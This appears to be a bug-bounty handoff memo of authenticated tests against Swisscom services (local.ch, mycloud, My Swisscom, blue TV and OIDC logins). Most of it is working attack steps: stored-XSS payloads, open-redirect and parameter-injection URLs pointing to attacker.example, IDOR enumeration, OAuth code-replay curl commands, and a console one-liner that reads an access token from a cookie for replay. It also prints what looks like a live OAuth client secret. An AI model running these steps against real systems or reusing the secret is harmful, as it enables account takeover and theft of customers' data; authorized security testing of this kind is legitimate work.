# Authenticated-session handoff — Swisscom estate (run on your local harness)
Scope reminder: *.swisscom.ch (incl. www.mycloud.swisscom.ch, identity/oidc/scl hosts), *.mycloud.ch, *.local.ch, *.blue.ch all in scope. Use your OWN accounts/listings only; benign markers (`alert(document.domain)` / a canary string). Each item = what to do → what result KILLS it vs ESCALATES it.

## 1. local.ch — stored HTML in business listing (HIGH if server doesn't sanitize)
Code: current Next.js chunk `2867-c9e7133b08fbd72a.js:2895` renders `entry.description.html` straight into `dangerouslySetInnerHTML`; the sanitize-html wrapper present in the Oct build is GONE from the Dec build. `5020-…js:92` does `window.open(bookingChannel.link|url)` on server fields.
Test (your localsearch/local.ch business account → edit your own listing):
  a. Description: `qzLOCqz<img src=x onerror=alert(document.domain)>` and a second variant `<a href="javascript:alert(document.domain)">x</a>`; save; open the PUBLIC detail page `https://www.local.ch/en/d/<your-slug>` logged-OUT in a clean profile.
  b. Booking/shop/WhatsApp channel link: `javascript:alert(document.domain)`; click the channel button on the public page.
  KILL: payload arrives entity-encoded / stripped (check the GraphQL response for `description.html` and `bookingChannels[].link` — if the API already returns it encoded/stripped, server sanitizes → dead).
  ESCALATE: alert fires → stored XSS on www.local.ch affecting every visitor; check which cookies/tokens are JS-readable on local.ch (next-auth session?) for ATO impact.

## 2. mycloud (www.mycloud.swisscom.ch) — storage app, sharing boundary (ATO-grade if it lands)
Code facts: 110k-line RequireJS/Knockout/jQuery monolith; jQuery 3.x with `$.UNSAFE_restoreLegacyHtmlPrefilter()` + jQuery Migrate (legacy `$(html)` prefilter re-enabled → CVE-2020-11022/11023-class `<style><style/><img onerror>`-style payloads parse again); hundreds of Knockout `html:`/jQuery `.html()` sinks over user-controlled names.
Test (two of your own accounts, A = attacker, B = victim):
  a. As A: create files/folders/albums/share-titles named `qzMCqz<img src=x onerror=alert(document.domain)>.jpg`, `<style><style/><img src=x onerror=alert(document.domain)>`, and `"><svg onload=alert(document.domain)>`; share the folder/album to B (direct share) AND create a public share link.
  b. As B (and logged-out via the public link): open the shared view, file list, lightbox/photo viewer, "shared with me", notifications, search results, activity log.
  KILL: names render as text everywhere (Knockout `text:`/`textContent`).
  ESCALATE: alert in B's session → stored XSS across the sharing boundary = ATO path (mycloud auth tokens/CSRF: `storageLoginService.InitializeCSRF()` + `EnhanceRequestHeaders` → read the header value from JS and replay a state-changing call, e.g. share-to-attacker).
  c. Also test the fragment pages logged-in: `https://www.mycloud.swisscom.ch/broker/#mismatch?username=a&loggedInUsername=b&returnType=qz` renders? (code says escaped → expect KILL; confirm visually).

## 3. mycloud broker → SCL login handoff: parameter injection (OAuth/ATO lane)
Code: `broker/scripts_…js` login page: `e.push("SNA="+brokerService.login.SNA)` (SNA = DOMPurify.sanitize(param) — HTML sanitizer, leaves `&`/`=`), `e.push("RURL="+encodeURIComponent(RURL))` … `document.location.replace("https://bwsso.login.scl.swisscom.ch/login?"+e.join("&"))`.
Test: open `https://www.mycloud.swisscom.ch/broker/#login?SNA=x%26RURL%3Dhttps%3A%2F%2Fattacker.example%26x%3D&RURL=https%3A%2F%2Fwww.mycloud.swisscom.ch%2F` and watch the outgoing `bwsso…/login?` request: does your injected `RURL=` land as a second param, and which one does SCL honor after you authenticate (first vs last)?
  KILL: SCL rejects/ignores duplicate RURL or validates RURL against an allowlist (redirects only to *.mycloud.*).
  ESCALATE: post-login redirect to attacker origin → open redirect in the login flow; then check whether any token/code rides along (fragment/query) → ATO. Also try `RURL` on its own (`#login?RURL=https://attacker.example`) and `//attacker`, `https://www.mycloud.swisscom.ch.attacker.example`, `https://attacker.example%23@www.mycloud.swisscom.ch`.

## 4. swisscom.ch My Swisscom (OCE Angular apps) — authenticated API surface (IDOR/BOLA)
Code: `UbcExchangeGenerator` POSTs author JSON to `/oce-api/soe/ubc/common/v1/input(/embedded)` and navigates to `targetUrl?exchangeId=<id>`; the exchangeId is a bearer-like handle. `ttiCustomerDataExchangeId` (header chunk) is read from `?ttiCustomerDataExchangeId=` and sent in the notifications API body.
Test (logged in as customer A, second customer B if you have one):
  a. Capture an `exchangeId` from any UBC flow; replay `GET <targetUrl>?exchangeId=<A's id>` as B / logged-out → does it prefill A's data (name, address, contract)?
  b. Enumerate `/oce-api/soe/ubc/common/v1/` and `/portal-services/*` endpoints seen in your session; swap customer identifiers (contract/subscription IDs) across A/B → BOLA.
  c. `?ttiCustomerDataExchangeId=<B's id>` on a page that posts it → does the notifications API return B's payload?
  KILL: 401/403 or empty on cross-account IDs. ESCALATE: other customer's PII/contract data → IDOR (report), chain to actions (change address/SIM/eSIM) → ATO-grade.
  d. While logged in, hit `https://www.swisscom.ch/omni-live-tool/api/assurance-frontend/test?inject=true` — externally it is 403. If your customer session gets 200/JSON, the live-tool CSPT (`?assurance-frontendlive=../../../<path>` → `script.src`) becomes live for authenticated users; then hunt a same-origin JSON-array endpoint reflecting a param into `src`.

## 5. blue TV (tv.blue.ch / blue.ch) — NOT yet collected (needs your session)
Test: with your blue TV login, run the same collector on the authenticated web player + account pages (`python3 collect_js.py <url> -H "Cookie: …"`), then: hash/search/postMessage → innerHTML; profile fields (profile name, device name, recording titles, PIN labels) with `<img src=x onerror=alert(document.domain)>` rendered in your own other profile/device → stored XSS; share/“watch together” links across accounts if present.

## 6. ocfe-assurance OIDC flow (angular-oauth2-oidc) — needs a real login to observe
Hosts: `identity.prod.mdl.swisscom.ch/login`, `oidc.login.scl.swisscom.ch`, `auth.prod.mdl.swisscom.ch`, return `https://www.swisscom.ch/portal-services/return-from-oidc`. Client uses implicit-style fragment handling (`code=/scope=/state=/session_state=` stripped from location).
Test logged-in: capture the full authorize → callback sequence; then replay the authorize URL with (a) `redirect_uri` tampered (`https://www.swisscom.ch.attacker.example/…`, `https://www.swisscom.ch/portal-services/return-from-oidc/../../<open-redirect>`, path-suffix, `%2F%2Fattacker`), (b) `state` removed/reused (CSRF-link your session), (c) `response_type=token`/`id_token token` to force tokens into the fragment, (d) `nonce` omitted. On the callback, check what lands in `location.hash` and whether `portal-services/return-from-oidc` reflects `state`/`error_description` into the page (XSS on the auth callback = ATO-equivalent).
  KILL: strict redirect_uri match, state enforced, callback escapes everything. ESCALATE: any accepted non-exact redirect_uri or reflected callback param.


## 7. (NEW, highest priority) mycloud code-replay & portal PKCE — two 5-minute tests that decide ATO
  a. **mycloud code replay (unbound exchange?)**: Profile A: open https://www.mycloud.swisscom.ch/login/ and log in; with DevTools Network open, grab the `code` from the `/login/?code=…` return (or the `get-token` POST body). Profile B (fresh, no cookies): `curl -X POST https://identity.prod.mdl.swisscom.ch/get-token -d 'grant_type=authorization_code&code=<CODE>'`. KILL: 400/401 or needs a cookie. ESCALATE: access_token for A → exchange is unbound → with identity's wildcard redirect_uri allowlist (*.mycloud.ch / *.mycloud.swisscom.ch, wildcard DNS) any code-leaking page on those zones = full ATO. Also replay `POST identity…/auth-code/bearer -d code=<CODE>`.
  b. **portal PKCE enforcement**: Profile A: start Login on www.swisscom.ch; capture the `code` on `/portal-services/return-from-oidc?code=…`. Then: `curl -X POST https://www.swisscom.ch/scel/uber_oauth/token -d 'grant_type=authorization_code&code=<CODE>&client_id=76f86bef-4d97-452d-86fc-9e13c7813fbe&client_secret=9e026b30008b48128df2dee3a6300bbd&template=uber&redirect_uri=https://www.swisscom.ch/portal-services/return-from-oidc'` (NO code_verifier). KILL: invalid_grant/PKCE required. ESCALATE: tokens → leaked client secret + no PKCE → any code leak = ATO; the callback's open redirect (confirmed) becomes the phishing vector.
  c. **callback state redirect (already confirmed unauth)**: no test needed — report-ready.

## 8. (NEW) mycloud token lives in a parent-domain, JS-readable cookie — confirm, then every XSS on `*.mycloud.swisscom.ch` = ATO
  a. Logged in on https://www.mycloud.swisscom.ch → DevTools → Application → Cookies: `mycloud-login_token` (value = URL-encoded JSON with `access_token`). Record Domain (expected `.mycloud.swisscom.ch`), HttpOnly (expected false), Secure, SameSite. Console: `JSON.parse(decodeURIComponent(document.cookie.match(/mycloud-login_token=([^;]+)/)[1])).access_token` → if it prints a token the cookie is script-readable across the zone.
  b. Replay the token from a fresh profile: `curl -H "Authorization: Bearer <TOKEN>" https://identity.prod.mdl.swisscom.ch/me` and `https://bootstrap.prod.mdl.swisscom.ch/bootstrap/private`. 200 = bearer, not bound → any token read = full account access. Note lifetime (`expires_in`).
  c. Because of (a), re-run the §2 stored-XSS tests (shared folder/file names, descriptions, Knockout `html:` bindings, jQuery legacy prefilter) on www.mycloud.swisscom.ch, and on these zone apps:
     - https://widget.mycloud.swisscom.ch/#/drive (Angular; notification text is bound with `[innerHTML]` through a `bypassSecurityTrustHtml` pipe, but every call site passes a static translation key (`translate.instant("upload.error")` etc.; the only parametrised one is `upload.termsNotAccepted` with a link) → low; just confirm no file/folder name ever appears in a notification).
     - https://react.mycloud.swisscom.ch/widget/<id> and /sharing/<shareId> (React; text rendering only, `dangerouslySetInnerHTML` found solely on the usage "migration-banner" fed by a translation + number; low — verify with a share whose name/description contains `<b>qz</b>` renders escaped).
     - https://sub.mycloud.swisscom.ch (Angular; no raw sinks found; accepts `?token=` from URL and uses it as bearer → confirm it is never echoed/stored; low).
  KILL for this section = cookie is host-only/HttpOnly or the zone apps all escape. ESCALATE = any script execution on any `*.mycloud.swisscom.ch` origin → `document.cookie` → `access_token` → §8b replay → ATO (crit).

## 9. (NEW) identity.prod.mdl.swisscom.ch — post-login delivery with a non-exact redirect_uri (needs a real login)
  Unauth result: `/login?client_id=mycloud&redirect_uri=<X>` accepts any https URL whose host is `*.mycloud.ch` / `*.mycloud.swisscom.ch` (wildcard subdomains incl. nonexistent ones; wildcard DNS resolves them to 194.209.222.104 → nginx 404) with any path/query/fragment/port; rejects foreign hosts, `@`, `\`, http.
  Test: start login via `https://identity.prod.mdl.swisscom.ch/login?client_id=mycloud&response_type=code&scope=openid&state=qz&redirect_uri=https%3A%2F%2Fwww.mycloud.swisscom.ch%2Fbroker%2F%3Fnext%3Dhttps%3A%2F%2Fexample.org` and complete SCL login. Capture the final 302 Location that carries `code=`. If it is the mutated URI (not the registered `/login`), redirect_uri is not pinned → combine with §7a (unbound exchange) and the wildcard allowlist: any code-leaking page on the zone becomes ATO. If the code is delivered to the registered `/login` regardless → KILL (redirect_uri only gates, not routes).

## Already KILLED — do NOT re-test
- identity /login redirect_uri authority confusion (`\\@`, `%5c@`, `:443@`, `#@`, `?@`, `%00`, `%09`, ideographic dot, single/triple slash, trailing-dot host, encoded dots) → all rejected.
- bwsso `/checklogin` RURL → only identity.prod.mdl.swisscom.ch accepted (foreign host → 500 page); no reflection.
- `/scl/callback/login` auth_state is a server-side id (tamper → 400/err route); no reflection.
- www.mycloud.swisscom.ch `/login?redirect=…` etc. → 301 trailing-slash only, no open redirect. `/broker/r/error` → 302 to `#error`, no reflection.
- `/scel/uber_oauth/authorize` redirect_uri → exact match only (any mutation → error page).
- www.swisscom.ch `return-from-oidc?state=javascript:…` → F5 WAF 403 for 18 encodings (open redirect with `//host` works, see report).
- identity `/get-token` CORS → only `https://www.mycloud.swisscom.ch` (credentials=true), other origins 403.
search.ch loadmore/autocomplete (server encodes); localsearch.ch REST (encodes); mycloud `#mismatch` username/returnType (allowlist+escape); live-tool JSON externally (403); deparam proto-pollution; FactsDebug; UrlPlaceholders live (600 pages, 0); bluewin setBrandingDay (CSS-only) / connector / admtmver (fixed 3rd-party host).
